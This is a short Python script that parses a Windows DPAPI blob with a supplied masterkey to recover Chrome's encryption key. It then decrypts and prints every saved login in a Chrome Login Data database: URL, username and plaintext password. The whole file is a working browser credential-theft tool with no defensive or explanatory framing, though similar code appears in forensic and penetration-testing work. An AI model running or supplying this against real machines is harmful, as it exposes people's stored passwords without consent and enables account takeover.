#!/usr/bin/env python3
"""Decrypt a DPAPI blob (AES-256 / SHA-512) with an already decrypted masterkey, then read Chrome logins (AES-GCM)."""
import sys, struct, hashlib, hmac, sqlite3
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives import padding
masterkey = bytes.fromhex(sys.argv[1].removeprefix('0x'))
blob = open(sys.argv[2], 'rb').read()
o = 44                                                    # version, guid, mk version, mk guid, flags
o += 4 + struct.unpack_from('<I', blob, o)[0]             # description
o += 8                                                    # crypt algo + length
n = struct.unpack_from('<I', blob, o)[0]; salt = blob[o+4:o+4+n]; o += 4 + n
o += 4 + struct.unpack_from('<I', blob, o)[0]             # hmac key
o += 8                                                    # hash algo + length
o += 4 + struct.unpack_from('<I', blob, o)[0]             # hmac
n = struct.unpack_from('<I', blob, o)[0]; data = blob[o+4:o+4+n]
session = hmac.new(hashlib.sha1(masterkey).digest(), salt, hashlib.sha512).digest()
dec = Cipher(algorithms.AES(session[:32]), modes.CBC(b'\0' * 16)).decryptor()
un = padding.PKCS7(128).unpadder()
key = un.update(dec.update(data) + dec.finalize()) + un.finalize()
print('Decrypted Local State key: 0x' + key.hex())
if len(sys.argv) > 3:
    db = sqlite3.connect(sys.argv[3])
    for url, user, val in db.execute('select origin_url, username_value, password_value from logins order by rowid'):
        pw = AESGCM(key).decrypt(val[3:15], val[15:], None).decode()
        print('URL: %s\nUsername: %s\nPassword: %s\n' % (url, user, pw))
